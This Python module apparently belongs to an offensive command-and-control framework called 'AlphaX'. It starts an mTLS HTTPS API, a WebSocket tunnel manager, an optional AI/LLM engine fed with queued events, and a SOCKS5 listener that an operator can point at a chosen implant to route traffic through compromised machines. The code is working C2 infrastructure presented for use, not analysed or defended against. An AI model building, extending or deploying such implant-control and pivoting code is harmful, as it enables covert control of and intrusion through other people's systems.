"""C2 server orchestrator: wires DB, API, WS tunnel, SOCKS5, AI engine."""
import asyncio
import logging
import os
import ssl

from aiohttp import web

from . import crypto
from .api import Api
from .database import Database
from .socks5 import Socks5Server
from .wsmanager import WsManager


class C2Server:
    def __init__(self, cfg):
        self.cfg = cfg
        self.key = crypto.derive_master_key(cfg["seed"], b"alphax-salt-v1")
        self.jwt_secret = crypto.derive_jwt_secret(cfg["seed"])
        self.db = Database(cfg, self.key)
        self.ws_mgr = WsManager(self.db, self.jwt_secret)
        self.socks = Socks5Server(self.ws_mgr, self.db)
        self.ai = None
        self._ai_throttle = {}
        self._socks_watch_task = None
        self._socks_spec = None
        self.log = logging.getLogger("alphax")

    # ------------------------------------------------------------ AI hooks
    def maybe_ai(self, kind, payload):
        if not self.cfg.get("ai_enabled"):
            return
        now = __import__("time").time()
        key = kind
        if now - self._ai_throttle.get(key, 0) < 30:
            return
        self._ai_throttle[key] = now
        self.db.enqueue_ai(kind, payload)

    # ------------------------------------------------------------- network
    def _ssl_context(self):
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(
            os.path.join(self.cfg["certs_dir"], "server.pem"),
            os.path.join(self.cfg["certs_dir"], "server.key"),
        )
        ctx.load_verify_locations(os.path.join(self.cfg["certs_dir"], "ca.pem"))
        ctx.verify_mode = ssl.CERT_REQUIRED
        return ctx

    async def _socks_watch(self):
        """Restart the SOCKS5 listener when the operator re-targets an implant."""
        while True:
            implant = self.db.get_setting("socks_implant")
            listen = self.db.get_setting("socks_listen", self.cfg["socks_listen"])
            spec = (implant, listen)
            if spec != self._socks_spec:
                self._socks_spec = spec
                if implant:
                    try:
                        host, _, port = listen.partition(":")
                        await self.socks.start(host, int(port), implant)
                    except Exception as e:
                        self.log.warning("SOCKS5 start failed: %s", e)
                else:
                    await self.socks.stop()
            await asyncio.sleep(2)

    # -------------------------------------------------------------- startup
    async def start(self):
        if self.cfg.get("ai_enabled"):
            try:
                from ai_agent.ai_engine import AIEngine
                self.ai = AIEngine(self.db, self.cfg)
                self.ai.start()
                self.log.info("AI agent engine started (heuristic"
                              + (" + LLM " + self.cfg["llm_url"] if self.cfg.get("llm_url") else "") + ")")
            except Exception as e:
                self.log.warning("AI engine failed to start: %s", e)

        app = Api(self).routes()
        self.runner = web.AppRunner(app, access_log=None)
        await self.runner.setup()
        self.site = web.TCPSite(self.runner, self.cfg["host"], self.cfg["port"],
                                ssl_context=self._ssl_context())
        await self.site.start()
        self.log.info("AlphaX C2 listening on https://%s:%s (mTLS required)",
                      self.cfg["host"], self.cfg["port"])
        self._socks_watch_task = asyncio.create_task(self._socks_watch())
        # keep the loop alive
        await asyncio.Event().wait()

    async def stop(self):
        if self.ai:
            self.ai.stop()
        await self.socks.stop()
        if self._socks_watch_task:
            self._socks_watch_task.cancel()
        if getattr(self, "runner", None):
            await self.runner.cleanup()
